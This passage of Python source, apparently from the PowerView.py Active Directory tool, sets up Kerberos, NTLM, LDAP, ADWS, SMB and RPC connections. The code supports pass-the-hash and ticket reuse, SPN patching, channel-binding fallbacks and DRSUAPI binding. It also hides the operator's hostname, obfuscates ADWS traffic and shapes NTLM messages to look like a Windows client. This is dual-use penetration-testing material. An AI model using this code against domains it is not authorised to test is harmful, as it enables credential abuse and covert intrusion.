				tgt, cipher, oldSessionKey, sessionKey = getKerberosTGT(userName, password, domain, lmhash, nthash, aesKey, kdcHost)
				self.TGT = {
					'KDC_REP': tgt,
					'cipher': cipher,
					'oldSessionKey': oldSessionKey,
					'sessionKey': sessionKey
				}
			
			if self.TGT is not None and '.' not in domain:
				# A NetBIOS domain is not a Kerberos realm: use the realm the KDC issued the TGT for,
				# otherwise the ldap3 user does not match the principal in the credential cache.
				realm = self._tgt_realm(self.TGT)
				if realm:
					if (service_domain or '').casefold() == domain.casefold():
						service_domain = realm
					if (kdc_domain or '').casefold() == domain.casefold():
						kdc_domain = realm
					domain = realm

			if self.TGT is not None and self.TGS is None:
				serverName = Principal(f'ldap/{target.lower()}', type=constants.PrincipalNameType.NT_SRV_INST.value)
				tgs, cipher, oldSessionKey, sessionKey = getKerberosTGS(serverName, kdc_domain or domain, kdcHost, self.TGT['KDC_REP'], self.TGT['cipher'], self.TGT['sessionKey'])
				self.TGS = {
					'KDC_REP': tgs,
					'cipher': cipher,
					'oldSessionKey': oldSessionKey,
					'sessionKey': sessionKey
				}
				ccache = CCache()
				ccache.fromTGS(tgs, oldSessionKey, sessionKey)

		if ccache is None:
			ccache = CCache()
			if self.TGS and 'oldSessionKey' in self.TGS and 'sessionKey' in self.TGS:
				ccache.fromTGS(self.TGS['KDC_REP'], self.TGS['oldSessionKey'], self.TGS['sessionKey'])
			elif self.TGT and 'oldSessionKey' in self.TGT and 'sessionKey' in self.TGT:
				ccache.fromTGT(self.TGT['KDC_REP'], self.TGT['oldSessionKey'], self.TGT['sessionKey'])

		principal = f'ldap/{target.lower()}@{service_domain.upper()}'
		creds = ccache.getCredential(principal, anySPN=False)
		if creds:
			creds_server_lower = creds['server'].prettyPrint().lower().decode('utf-8')
			creds_server = creds['server'].prettyPrint().decode('utf-8')
			if creds_server_lower.split('@')[0] != creds_server.split('@')[0]:
				logging.debug('SPN not in lowercase, patching SPN')
				new_creds = self.patch_spn(creds, principal)
				self.TGS = new_creds.toTGS(principal)
				ccache.credentials.append(new_creds)
				temp_ccache = tempfile.NamedTemporaryFile()
				ccache.saveFile(temp_ccache.name)
				cred_store = {'ccache': f'FILE:{temp_ccache.name}'}
			else:
				logging.debug('SPN is good, no patching needed')
				temp_ccache = tempfile.NamedTemporaryFile()
				ccache.saveFile(temp_ccache.name)
				cred_store = {'ccache': f'FILE:{temp_ccache.name}'}
		else:
			logging.debug('TGS not found in KRB5CCNAME, looking for '
					'TGS with alternative SPN')
			creds = ccache.getCredential(principal, anySPN=True)
			if creds:
				logging.debug('Alternative TGS found, patching SPN')
				new_creds = self.patch_spn(creds, principal)
				ccache.credentials.append(new_creds)
				temp_ccache = tempfile.NamedTemporaryFile()
				ccache.saveFile(temp_ccache.name)
				cred_store = {'ccache': f'FILE:{temp_ccache.name}'}
			else:
				temp_ccache = tempfile.NamedTemporaryFile()
				ccache.saveFile(temp_ccache.name)
				cred_store = {'ccache': f'FILE:{temp_ccache.name}'}
		logging.debug(f'LDAP binding parameters: server = {target} / user = {username} '
			   '/ Kerberos auth')

		ldap_connection_kwargs = {
			"receive_timeout": getattr(self.args, "ldap_timeout", 30),
			"server": ldap_server,
			"user": f"{username}@{domain.upper()}",
			"raise_exceptions": True,
			"authentication": ldap3.SASL,
			"sasl_mechanism": ldap3.KERBEROS,
			"sasl_credentials": (target,),
			"cred_store": cred_store
		}
		use_ssl = bool(ldap_server.ssl)
		ldap_connection_kwargs.update(self._security_kwargs(use_ssl, ldap3.SASL, ldap3.KERBEROS, sign_and_seal=sign_and_seal, channel_binding=channel_binding))

		logging.debug('Connecting to LDAP with parameters:')
		for k, v in ldap_connection_kwargs.items():
			logging.debug(f'  {k}: {v}')
		try:
			ldap_connection = self._new_ldap3_connection(**ldap_connection_kwargs)
		except ldap3.core.exceptions.LDAPInvalidValueError as e:
			raise ConnectionSetupError(str(e))

		fallback_args = (ldap_connection, target, username, password, domain, lmhash, nthash, aesKey, kdcHost, use_ssl, channel_binding)
		channel_binding_disabled = channel_binding is False or (channel_binding is None and not getattr(self, 'channel_binding', True))
		if use_ssl and channel_binding_disabled:
			# ldap3 always binds GSSAPI to the TLS channel, so use the SPNEGO bind to honour --no-channel-binding
			logging.debug("Channel binding disabled, using the SPNEGO Kerberos bind")
			channel_bound = self._kerberos_spnego_fallback(*fallback_args)
			self._set_session_security_state(ldap_connection, channel_binding=channel_bound)
			return ldap_server, ldap_connection
		try:
			ldap_connection.bind()
			channel_bound = use_ssl
		except ldap3.core.exceptions.LDAPSocketOpenError as e:
			if tls:
				raise
			raise ConnectionSetupError(f"LDAP socket open error: {str(e)}")
		except ldap3.core.exceptions.LDAPStrongerAuthRequiredResult:
			raise ConnectionSetupError(self._signing_required_error(ldap3.SASL))
		except ldap3.core.exceptions.LDAPAuthMethodNotSupportedResult:
			logging.warning("Server returns LDAPAuthMethodNotSupportedResult.")
			if is_proxychains():
				logging.warning("This might caused by gssapi is not supported via proxychains. Try to use https://github.com/hmgle/graftcp instead.")
			
			logging.warning("Falling back to the SPNEGO Kerberos bind")
			channel_bound = self._kerberos_spnego_fallback(*fallback_args)
		except Exception as e:
			if self.stack_trace:
				raise e
			logging.warning(f"Unknown error: {e}. Falling back to the SPNEGO Kerberos bind")
			channel_bound = self._kerberos_spnego_fallback(*fallback_args)

		self._set_session_security_state(ldap_connection, channel_binding=channel_bound)
		return ldap_server, ldap_connection

	def _kerberos_spnego_fallback(self, connection, target, username, password, domain, lmhash, nthash, aesKey, kdcHost, use_ssl, channel_binding=None):
		send_channel_binding = self._wants_channel_binding(use_ssl, channel_binding)
		login = lambda cb: self._kerberos_spnego_bind(connection, target, username, password, domain, lmhash, nthash, aesKey, kdcHost=kdcHost, useCache=self.no_pass, channel_binding=cb)
		try:
			return login(send_channel_binding)
		except ldap3.core.exceptions.LDAPStrongerAuthRequiredResult:
			raise ConnectionSetupError(self._signing_required_error(ldap3.SASL))
		except GSSError as e:
			raise ConnectionSetupError(f"Kerberos sign and seal setup failed: {e}")
		except ldap3.core.exceptions.LDAPInvalidCredentialsResult as e:
			if CHANNEL_BINDING_ERROR not in str(e):
				raise
			if send_channel_binding:
				logging.warning("Server rejected the Kerberos channel binding token. Retrying without channel binding")
				try:
					return login(False)
				except ldap3.core.exceptions.LDAPInvalidCredentialsResult as retry_error:
					if CHANNEL_BINDING_ERROR not in str(retry_error):
						raise
			raise ConnectionSetupError(self._channel_binding_required_error())

	def _ntlm_bind(self, session, domain, username, password, lmhash, nthash, security):
		try:
			return self._ntlm_spnego_bind(session, domain, username, password, lmhash, nthash, security)
		except (ldap3.core.exceptions.LDAPOperationResult, ldap3.core.exceptions.LDAPCommunicationError):
			raise
		except Exception as e:
			logging.debug(f"SPNEGO NTLM bind failed ({e}), falling back to Sicily NTLM bind")
			try:
				session.unbind()
			except Exception:
				pass
			return session.bind()

	def _ntlm_spnego_bind(self, session, domain, username, password, lmhash, nthash, security):
		from impacket.ntlm import getNTLMSSPType3, VERSION, hmac_md5, NTLMSSP_NEGOTIATE_SEAL, NTLMSSP_TARGET_TYPE_DOMAIN, NTLMSSP_TARGET_TYPE_SERVER

		if session.closed:
			session.open(read_server_info=False)
		channel_binding_value = b''
		if 'channel_binding' in security:
			peer_certificate = getattr(session.server.tls, 'peer_certificate', None)
			if peer_certificate:
				channel_binding_value = tls_channel_binding_token(peer_certificate)
		seal = 'session_security' in security

		# Same shape as a Windows LDAP client binding with explicit credentials (GSS-SPNEGO carrying raw NTLMSSP)
		version = VERSION()
		version['ProductMajorVersion'], version['ProductMinorVersion'], version['ProductBuild'] = WINDOWS_NTLM_VERSION
		negotiate = NTLMAuthNegotiate()
		negotiate['flags'] = WINDOWS_NTLM_NEGOTIATE_FLAGS if seal else WINDOWS_NTLM_NEGOTIATE_FLAGS & ~(NTLMSSP_NEGOTIATE_SIGN | NTLMSSP_NEGOTIATE_SEAL)
		negotiate['os_version'] = version
		negotiate_data = negotiate.getData()

		def sasl_bind(credentials):
			request = ldap3.operation.bind.bind_operation(session.version, ldap3.SASL, '', None, 'GSS-SPNEGO', credentials)
			session.sasl_in_progress = True
			try:
				return session.post_send_single_response(session.send('bindRequest', request, None))[0]
			finally:
				session.sasl_in_progress = False

		result = sasl_bind(negotiate_data)
		challenge = result.get('saslCreds') or b''
		if result['result'] != ldap3.core.results.RESULT_SASL_BIND_IN_PROGRESS or not challenge.startswith(b'NTLMSSP\x00'):
			raise ConnectionSetupError(f"Unexpected NTLM negotiate response: {result.get('description')}")

		lm = unhexlify(lmhash) if lmhash else ''
		nt = unhexlify(nthash) if nthash else ''
		authenticate, session_key = getNTLMSSPType3(negotiate, challenge, username, password or '', domain, lm, nt,
			use_ntlmv2=True, channel_binding_value=channel_binding_value, service='ldap', version=version)
		authenticate['flags'] = NTLMAuthChallenge(challenge)['flags'] & ~(NTLMSSP_TARGET_TYPE_DOMAIN | NTLMSSP_TARGET_TYPE_SERVER)
		# Read at bind time: CONNECTION.__init__ patches gethostname to hide the operator's real hostname
		authenticate['host_name'] = socket.gethostname().encode('utf-16le')
		authenticate['MIC'] = b'\x00' * 16
		authenticate['MIC'] = hmac_md5(session_key, negotiate_data + challenge + authenticate.getData())
		result = sasl_bind(authenticate.getData())
		if result['result'] != ldap3.core.results.RESULT_SUCCESS:
			return False

		session.bound = True
		if seal:
			session.ntlm_client = SpnegoNtlmSeal(authenticate['flags'], session_key)
		session.refresh_server_info()
		return True

	def _kerberos_spnego_bind(self, connection, target, user, password, domain='', lmhash='', nthash='', aesKey='', kdcHost=None, useCache=True, channel_binding=False):
		from powerview.lib.krb5.kerberosv5 import getKerberosType1

		if self.TGT or self.TGS:
			useCache = False
		seal = connection.session_security == ldap3.ENCRYPT

		# Ensure a clean connection for the SPNEGO bind (prior SASL attempt may
		# have left the socket in a bad state, e.g. after gssapi fallback)
		try:
			if not connection.closed:
				connection.unbind()
		except Exception:
			pass
		connection.open(read_server_info=False)

		channel_binding_value = None
		peer_certificate = getattr(connection.server.tls, 'peer_certificate', None) if connection.server.ssl else None
		if channel_binding and peer_certificate:
			channel_binding_value = tls_channel_binding_token(peer_certificate)
			logging.debug("Adding TLS channel binding token to the Kerberos authenticator")

		authenticator_time = datetime.now(timezone.utc)
		cipher, session_key, blob = getKerberosType1(
			user, password, domain, lmhash, nthash,
			aesKey=aesKey,
			TGT=self.TGT,
			TGS=self.TGS,
			targetName=target,
			kdcHost=kdcHost,
			useCache=useCache,
			dce_style=False,
			targetService='ldap',
			mutual_auth=seal,
			channel_binding_value=channel_binding_value,
			authenticator_time=authenticator_time,
		)

		request = ldap3.operation.bind.bind_operation(
			connection.version, connection.authentication, connection.user,
			None, 'GSS-SPNEGO', blob
		)

		connection.sasl_in_progress = True
		try:
			response = connection.post_send_single_response(connection.send('bindRequest', request, None))
		finally:
			connection.sasl_in_progress = False
		if response[0]['result'] != 0:
			raise Exception(response)

		if seal:
			context = accept_ap_rep(SPNEGO_NegTokenResp(response[0]['saslCreds'])['ResponseToken'], cipher, session_key, authenticator_time)
			install_ldap_protection(connection, context, LDAP_SASL_BUFFER_SIZE)
		else:
			connection.session_security = None
		connection.bound = True
		connection.refresh_server_info()

		return channel_binding_value is not None

	def init_ldap_schannel_connection(self, target, tls, _retry_depth=0):
		if _retry_depth > 3:
			raise ConnectionSetupError("Maximum schannel retry depth exceeded")
		ldap_server_kwargs = {
			"connect_timeout": getattr(self.args, "ldap_timeout", 30),
			"host": target,
			"get_info": ldap3.ALL,
			"use_ssl": True if self.use_gc_ldaps or self.use_ldaps else False,
			"tls": tls,
			"port": self.port,
			"formatter": self._get_formatter()
		}

		proto, use_ssl, port = self._resolve_protocol(tls=self.use_ldaps or self.use_gc_ldaps)
		if proto:
			self.proto = proto
			ldap_server_kwargs["use_ssl"] = use_ssl
			ldap_server_kwargs["port"] = port

		ldap_server = ldap3.Server(**ldap_server_kwargs)

		ldap_connection_kwargs = {
			"receive_timeout": getattr(self.args, "ldap_timeout", 30),
			"server": ldap_server,
			"user": None,
			"raise_exceptions": True,
			"authentication": ldap3.SASL,
			"sasl_mechanism": ldap3.EXTERNAL
		}

		if self.ldap_user_dn:
			ldap_connection_kwargs["sasl_credentials"] = f"dn:{self.ldap_user_dn}"

		if not ldap_server_kwargs.get("use_ssl"):
			ldap_connection_kwargs["auto_bind"] = ldap3.AUTO_BIND_TLS_BEFORE_BIND

		try:
			logging.debug('Connecting to LDAP with parameters:')
			for k, v in ldap_connection_kwargs.items():
				logging.debug(f'  {k}: {v}')
			ldap_session = self._new_ldap3_connection(**ldap_connection_kwargs)
			if ldap_session.closed:
				ldap_session.open()
		except ldap3.core.exceptions.LDAPInvalidCredentialsResult as e:
			if CHANNEL_BINDING_ERROR in str(e):
				message = "Server requires channel binding for this certificate bind"
			else:
				message = f"Schannel authentication failed: {str(e)}"
			raise ConnectionSetupError(message)
		except ldap3.core.exceptions.LDAPStrongerAuthRequiredResult as e:
			raise ConnectionSetupError("LDAP signing is enforced by the server")
		except ldap3.core.exceptions.LDAPInappropriateAuthenticationResult as e:
			raise ConnectionSetupError(f"Certificate bind refused by the server: {(e.message or e.description or '').rstrip(chr(0)).strip()}")
		except ldap3.core.exceptions.LDAPInvalidValueError as e:
			logging.error(str(e))
			raise ConnectionSetupError(str(e))
		except Exception as e:
			logging.error(f"Error during schannel authentication with error: {str(e)}")
			raise ConnectionSetupError(f"Schannel authentication failed: {str(e)}")

		if ldap_session.result is not None and ldap_session.result.get("result", 0) != 0:
			logging.error(f"AuthError: {ldap_session.result}")
			raise ConnectionSetupError(f"Authentication error: {ldap_session.result}")

		self._set_session_security_state(ldap_session)
		return ldap_server, ldap_session

	def init_adws_connection(self, target, domain=None, username=None, password=None, lmhash=None, nthash=None, auth_method=ldap3.NTLM, aesKey='', kdcHost=None, use_kerberos=False, no_pass=False):
		self.proto = "ADWS"

		adws_server_kwargs = {
			"host": target,
			"port": 9389,
			"formatter": self._get_formatter()
		}
		adws_server = adws.Server(**adws_server_kwargs)

		adws_connection_kwargs = {
			"user": username,
			"password": password,
			"domain": domain,
			"lmhash": lmhash,
			"nthash": nthash,
			"raise_exceptions": True,
			"aesKey": aesKey,
			"kdcHost": kdcHost,
			"use_kerberos": use_kerberos,
			"no_pass": no_pass,
			"receive_timeout": getattr(self.args, "ldap_timeout", 30),
			"connect_address": self._kerberos_transport_address(target) if use_kerberos else target,
		}
		try:
			adws_connection = adws.Connection(adws_server, **adws_connection_kwargs)
			apply_obfuscation(adws_connection, self.obfuscation)
			# Pass cached TGT to avoid re-requesting from KDC
			if use_kerberos and self.TGT:
				adws_connection._cached_tgt = self.TGT
			adws_server, adws_session = adws_connection.connect(get_info=True)
			# Cache TGT back for reuse by other protocols
			if use_kerberos and self.TGT is None and adws_connection._cached_tgt:
				self.TGT = adws_connection._cached_tgt
			return adws_server, adws_session
		except Exception as e:
			if self.args.stack_trace:
				raise e
			else:
				logging.error(f"Error during ADWS authentication with error: {str(e)}")
			raise ConnectionSetupError(f"ADWS authentication failed: {str(e)}")

	def init_ldap_connection(self, target, tls, domain=None, username=None, password=None, lmhash=None, nthash=None, auth_aes_key=None, sign_and_seal=None, channel_binding=None, auth_method=ldap3.NTLM, _retry_depth=0):
		if _retry_depth > 3:
			raise ConnectionSetupError("Maximum LDAP connection retry depth exceeded")
		ldap_server_kwargs = {
			"connect_timeout": getattr(self.args, "ldap_timeout", 30),
			"host": target,
			"get_info": ldap3.ALL,
			"allowed_referral_hosts": [('*', True)],
			"mode": ldap3.IP_V4_PREFERRED,
			"tls": tls,
			"formatter": self._get_formatter()
		}

		proto, use_ssl, port = self._resolve_protocol(tls)
		if proto:
			self.proto = proto
			ldap_server_kwargs["use_ssl"] = use_ssl
			ldap_server_kwargs["port"] = port

		bind = False

		ldap_server = ldap3.Server(**ldap_server_kwargs)
		
		user = None
		if auth_method == ldap3.NTLM:
			user = f'{domain}\\{username}'
		elif auth_method == ldap3.SIMPLE or auth_method == ldap3.SASL:
			user = f'{username}@{domain}'
		else:
			user = username

		ldap_connection_kwargs = {
			"receive_timeout": getattr(self.args, "ldap_timeout", 30),
			"user":user,
			"raise_exceptions": True,
			"authentication": auth_method
		}
		logging.debug(f"Authentication: {auth_method}, User: {user}")

		use_ssl = bool(ldap_server.ssl)
		security = self._security_kwargs(use_ssl, auth_method, sign_and_seal=sign_and_seal, channel_binding=channel_binding)
		ldap_connection_kwargs.update(security)
		if auth_method == ldap3.SIMPLE and not use_ssl:
			logging.warning("SIMPLE bind over plain LDAP sends the password in cleartext")
		retry_kwargs = dict(target=target, tls=tls, domain=domain, username=username, password=password, lmhash=lmhash, nthash=nthash, auth_aes_key=auth_aes_key, sign_and_seal=sign_and_seal, channel_binding=channel_binding, auth_method=auth_method, _retry_depth=_retry_depth + 1)
		
		logging.debug(f"Connecting to {ldap_server_kwargs['host']}, Port: {ldap_server_kwargs['port']}, SSL: {ldap_server_kwargs['use_ssl']}")
		if nthash:
			ldap_connection_kwargs["password"] = f'{lmhash}:{nthash}'
		elif password is not None:
			ldap_connection_kwargs["password"] = password
		
		try:
			logging.debug('Connecting to LDAP with parameters:')
			for k, v in ldap_connection_kwargs.items():
				if k == "password":
					logging.debug(f'  {k}: **********')
				else:
					logging.debug(f'  {k}: {v}')
			ldap_session = self._new_ldap3_connection(ldap_server, **ldap_connection_kwargs)
			if auth_method == ldap3.NTLM:
				bind = self._ntlm_bind(ldap_session, domain, username, password, lmhash, nthash, security)
			else:
				bind = ldap_session.bind()
		except ldap3.core.exceptions.LDAPInvalidCredentialsResult as e:
			logging.debug("Server returns invalidCredentials")
			if CHANNEL_BINDING_ERROR in str(ldap_session.result):
				if "channel_binding" in security:
					logging.warning("Server rejected the channel binding token. Retrying without channel binding")
					retry_kwargs["channel_binding"] = False
					return self.init_ldap_connection(**retry_kwargs)
				if auth_method == ldap3.NTLM and use_ssl and not self.channel_binding_supported and password and not (lmhash or nthash):
					logging.warning("Channel binding is enforced but not supported by the installed ldap3. Falling back to SIMPLE authentication")
					retry_kwargs["auth_method"] = ldap3.SIMPLE
					return self.init_ldap_connection(**retry_kwargs)
				raise ConnectionSetupError(self._channel_binding_required_error())
		except ldap3.core.exceptions.LDAPStrongerAuthRequiredResult as e:
			raise ConnectionSetupError(self._signing_required_error(auth_method))
		except (ldap3.core.exceptions.LDAPInappropriateAuthenticationResult, ldap3.core.exceptions.LDAPUnwillingToPerformResult) as e:
			raise ConnectionSetupError(f"Bind refused by the server: {(e.message or e.description or '').rstrip(chr(0)).strip()}")
		except ldap3.core.exceptions.LDAPInvalidValueError as e:
			logging.error(str(e))
			raise ConnectionSetupError(str(e))
		except ldap3.core.exceptions.LDAPOperationsErrorResult as e:
			logging.error(f"Failed to bind with error: {str(e)}")
			raise ConnectionSetupError(f"Failed to bind: {str(e)}")

		if not bind:
			error_code = ldap_session.result['message'].split(",")[2].replace("data","").strip()
			error_status = LDAP.resolve_err_status(error_code)
			if error_code and error_status:
				# logging.error(f"Bind not successful - {ldap_session.result['description']} [{error_status}]")
				logging.debug(f"{ldap_session.result['message']}")
			else:
				logging.error(f"Unexpected Error: {str(ldap_session.result['message'])}")

			raise ConnectionSetupError(f"Bind not successful: {ldap_session.result.get('description', 'unknown error')} [{error_status}]")
		else:
			logging.debug("Bind SUCCESS!")

		self._set_session_security_state(ldap_session, channel_binding="channel_binding" in security)
		return ldap_server, ldap_session

	def init_smb_session(self, host, username=None, password=None, nthash=None, lmhash=None, aesKey=None, domain=None, timeout=10, useCache=True, force_new=False, show_exceptions=True):
		"""
		Initialize or retrieve an SMB session using the connection pool
		
		Args:
			host: Target host name or IP
			username: Username for authentication
			password: Password for authentication
			nthash: NT hash for authentication
			lmhash: LM hash for authentication
			aesKey: AES key for Kerberos authentication
			domain: Domain for authentication
			timeout: Connection timeout
			useCache: Whether to use Kerberos cache
			force_new: Force creation of new connection (removes existing)
			
		Returns:
			SMBConnection object
			
		Raises:
			ConnectionError: If connection cannot be established
		"""
		if force_new:
			self._smb_pool.remove_connection(host)
		
		def smb_connection_factory():
			return self._create_smb_connection(host, username, password, nthash, lmhash, aesKey, domain, timeout, useCache)
		
		try:
			return self._smb_pool.get_connection(host, smb_connection_factory, show_exceptions=show_exceptions)
		except Exception as e:
			if show_exceptions:
				logging.error(f"Failed to get SMB connection for host {host}: {str(e)}")
				raise

	def _create_smb_connection(self, host, username=None, password=None, nthash=None, lmhash=None, aesKey=None, domain=None, timeout=10, useCache=True):
		"""
		Create a new SMB connection with enhanced error handling and port fallback
		
		Args:
			host: Target host name or IP
			username: Username for authentication
			password: Password for authentication
			nthash: NT hash for authentication
			lmhash: LM hash for authentication
			aesKey: AES key for Kerberos authentication
			domain: Domain for authentication
			timeout: Connection timeout
			useCache: Whether to use Kerberos cache
			
		Returns:
			SMBConnection object
			
		Raises:
			ConnectionError: If connection cannot be established on any port
		"""
		username = username if username is not None else self.username
		password = password if password is not None else self.password
		nthash = nthash if nthash is not None else self.nthash
		lmhash = lmhash if lmhash is not None else self.lmhash
		aesKey = aesKey if aesKey is not None else self.auth_aes_key
		domain = domain if domain is not None else self.domain
		
		if aesKey:
			useKerberos = True
			useCache = False
		else:
			useKerberos = self.use_kerberos

		ports = [445, 139] if not hasattr(self.args, 'smb_port') else [self.args.smb_port]
		
		for port in ports:
			conn = None
			try:
				logging.debug(f"[SMB] Attempting connection to {host}:{port}")
				conn = SMBConnection(host, host, sess_port=port, timeout=timeout)

				if useKerberos:
					self._handle_kerberos_smb_auth(conn, username, password, domain, lmhash, nthash, aesKey, useCache)
				else:
					conn.login(username, password, domain, lmhash, nthash)

				logging.debug(f"[SMB] Successfully connected to {host}:{port}")
				return conn

			except OSError as e:
				if conn:
					try: conn.close()
					except Exception: pass
				if port == 445 and 139 in ports:
					logging.debug(f"[SMB] Port 445 failed for {host}, trying 139: {str(e)}")
					continue
				else:
					logging.debug(f"[SMB] Connection failed to {host}:{port}: {str(e)}")
					raise
			except (SessionError, AssertionError) as e:
				if conn:
					try: conn.close()
					except Exception: pass
				logging.debug(f"[SMB] Authentication failed to {host}:{port}: {str(e)}")
				raise
		
		raise ConnectionError(f"Failed to establish SMB connection to {host} on any port")

	def _handle_kerberos_smb_auth(self, conn, username, password, domain, lmhash, nthash, aesKey, useCache):
		"""
		Handle Kerberos authentication for SMB connections
		
		Args:
			conn: SMBConnection object
			username: Username for authentication
			password: Password for authentication
			domain: Domain for authentication
			lmhash: LM hash for authentication
			nthash: NT hash for authentication
			aesKey: AES key for authentication
			useCache: Whether to use Kerberos cache
		"""
		if self.TGT and self.TGS:
			useCache = False

		if useCache:
			import os
			from impacket.krb5.ccache import CCache
			from impacket.krb5.kerberosv5 import KerberosError
			from impacket.krb5 import constants

			try:
				ccache = CCache.loadFile(os.getenv('KRB5CCNAME'))
			except Exception as e:
				logging.debug(f'Could not load KRB5CCNAME: {str(e)}')
			else:
				if domain == '':
					domain = ccache.principal.realm['data'].decode('utf-8')
					logging.debug(f'Domain retrieved from CCache: {domain}')

				logging.debug(f'Using Kerberos Cache: {os.getenv("KRB5CCNAME")}')
				principal = f'cifs/{self.targetIp.upper()}@{domain.upper()}'

				creds = ccache.getCredential(principal)
				if creds is None:
					principal = f'krbtgt/{domain.upper()}@{domain.upper()}'
					creds = ccache.getCredential(principal)
					if creds is not None:
						self.TGT = creds.toTGT()
						logging.debug('Using TGT from cache')
					else:
						logging.debug('No valid credentials found in cache')
				else:
					self.TGS = creds.toTGS(principal)
					logging.debug('Using TGS from cache')

				if username == '' and creds is not None:
					username = creds['client'].prettyPrint().split(b'@')[0].decode('utf-8')
					logging.debug(f'Username retrieved from CCache: {username}')
				elif username == '' and len(ccache.principal.components) > 0:
					username = ccache.principal.components[0]['data'].decode('utf-8')
					logging.debug(f'Username retrieved from CCache: {username}')
		
		conn.kerberosLogin(username, password, domain, lmhash, nthash, aesKey, self.dc_ip, self.TGT, self.TGS)

	def init_samr_session(self):
		if not self.samr:
			self.samr = self.connectSamr()
		return self.samr

	@staticmethod
	def get_dynamic_endpoint(interface, target, port=135, timeout=10):
		if not isinstance(interface, bytes) and isinstance(interface, str):
			interface = uuidtup_to_bin((interface, "0.0"))

		string_binding = rf"ncacn_ip_tcp:{target}[{port}]"
		logging.debug(f"[Connections:get_dynamic_endpoint] Connecting to {string_binding}")
		rpctransport = transport.DCERPCTransportFactory(string_binding)
		rpctransport.set_connect_timeout(timeout)
		dce = rpctransport.get_dce_rpc()
		dce.connect()
		logging.debug(f"[Connections:get_dynamic_endpoint] Connected to {string_binding}")
		return epm.hept_map(target, interface, protocol="ncacn_ip_tcp", dce=dce)

	def connectSamr(self):
		rpctransport = transport.SMBTransport(self.dc_ip, filename=r'\samr')

		if hasattr(rpctransport, 'set_credentials'):
			rpctransport.set_credentials(self.username, self.password, self.domain, lmhash=self.lmhash, nthash=self.nthash, aesKey=self.auth_aes_key, TGT=self.TGT, TGS=self.TGS)

		rpctransport.set_kerberos(self.use_kerberos, kdcHost=self.kdcHost)
		if self.use_kerberos and is_ipaddress(self.dc_ip) and self.kdcHost and is_valid_fqdn(self.kdcHost):
			rpctransport.setRemoteName(self.kdcHost)

		dce = None
		try:
			dce = rpctransport.get_dce_rpc()
			if self.use_kerberos:
				dce.set_auth_type(RPC_C_AUTHN_GSS_NEGOTIATE)
			dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
			dce.connect()
			dce.bind(samr.MSRPC_UUID_SAMR)
			return dce
		except Exception:
			if dce:
				try: dce.disconnect()
				except Exception: pass
			return None

	# stole from PetitPotam.py
	# TODO: FIX kerberos auth
	def connectRPCTransport(self,
		host=None,
		username=None,
		password=None,
		domain=None,
		lmhash=None,
		nthash=None,
		stringBindings=None,
		interface_uuid=None,
		port=None,
		auth=True,
		set_authn=False,
		authn_level=None,
		raise_exceptions=False
	):
		if self.stack_trace:
			raise_exceptions = True

		if not host:
			host = self.dc_ip

		if not domain:
			domain = getattr(self, 'auth_domain', self.domain)

		if not username:
			username = self.username

		if username:
			if username and ('/' in username or '\\' in username):
				domain, username = username.replace('/', '\\').split('\\')
			elif '@' in username:
				username, domain = username.split('@')

		if not password:
			password = self.password

		if not nthash:
			nthash = self.nthash

		if not lmhash:
			lmhash = self.lmhash

		logging.debug(f"[RPCTransport] Using credentials: {username}, **********, {domain}, {lmhash}, {nthash}")

		if not stringBindings:
			stringBindings = epm.hept_map(host, samr.MSRPC_UUID_SAMR, protocol ='ncacn_ip_tcp')

		logging.debug(f"[RPCTransport] Connecting to {stringBindings}")
		rpctransport = transport.DCERPCTransportFactory(stringBindings)
		if port is not None:
			rpctransport.set_dport(port)

		if hasattr(rpctransport, 'set_credentials') and auth:
			rpctransport.set_credentials(username, password, domain, lmhash, nthash, TGT=self.TGT)

		if hasattr(rpctransport, 'set_kerberos') and self.use_kerberos and auth:
			rpctransport.set_kerberos(self.use_kerberos, kdcHost=self.kdcHost)

		if host:
			rpctransport.setRemoteHost(host)
			if self.use_kerberos and is_ipaddress(host) and self.kdcHost and is_valid_fqdn(self.kdcHost):
				rpctransport.setRemoteName(self.kdcHost)

		dce = rpctransport.get_dce_rpc()
		if self.use_kerberos:
			dce.set_auth_type(RPC_C_AUTHN_GSS_NEGOTIATE)

		if authn_level is not None:
			dce.set_auth_level(authn_level)
		elif set_authn:
			dce.set_auth_type(RPC_C_AUTHN_WINNT)
			dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)

		try:
			dce.connect()
			if interface_uuid:
				dce.bind(interface_uuid)
			return dce
		except SessionError as e:
			try: dce.disconnect()
			except Exception: pass
			logging.debug(f"[RPCTransport:SessionError] {str(e)}")
			if raise_exceptions:
				raise e
			else:
				return
		except Exception as e:
			try: dce.disconnect()
			except Exception: pass
			logging.debug(f"[RPCTransport:Exception] {str(e)}")
			if raise_exceptions:
				raise e
			else:
				return

	def connectEVEN6(self, host, username=None, password=None, domain=None, lmhash=None, nthash=None):
		"""Connect to EVEN6 RPC endpoint and return an EventLogQuery instance.

		Tries TCP via EPM first (required for Server 2025), falls back to named pipe.
		"""
		from powerview.modules.eventlog import EventLogQuery

		eq = EventLogQuery(self)
		if eq.connect_even6(host, username=username, password=password, domain=domain, lmhash=lmhash, nthash=nthash):
			return eq
		return None

	# stolen from pywerview
	def create_rpc_connection(self, host, pipe):
		binding_strings = dict()
		binding_strings['srvsvc'] = srvs.MSRPC_UUID_SRVS
		binding_strings['wkssvc'] = wkst.MSRPC_UUID_WKST
		binding_strings['samr'] = samr.MSRPC_UUID_SAMR
		binding_strings['svcctl'] = scmr.MSRPC_UUID_SCMR
		binding_strings['drsuapi'] = drsuapi.MSRPC_UUID_DRSUAPI

		# TODO: try to fallback to TCP/139 if tcp/445 is closed
		if pipe == r'\drsuapi':
			string_binding = epm.hept_map(host, drsuapi.MSRPC_UUID_DRSUAPI,
										  protocol='ncacn_ip_tcp')
			rpctransport = transport.DCERPCTransportFactory(string_binding)
			rpctransport.set_credentials(username=self.username, password=self.password,
										 domain=self.domain, lmhash=self.lmhash,
										 nthash=self.nthash, TGT=self.TGT, TGS=self.TGS)
		else:
			rpctransport = transport.SMBTransport(host, 445, pipe,
												  username=self.username, password=self.password,
												  domain=self.domain, lmhash=self.lmhash,
												  nthash=self.nthash, doKerberos=self.use_kerberos, TGT=self.TGT, TGS=self.TGS)

		if self.use_kerberos and is_ipaddress(host) and self.kdcHost and is_valid_fqdn(self.kdcHost):
			rpctransport.setRemoteName(self.kdcHost)
			rpctransport.set_kerberos(self.use_kerberos, kdcHost=self.kdcHost)

		rpctransport.set_connect_timeout(10)
		dce = rpctransport.get_dce_rpc()

		if pipe == r'\drsuapi':
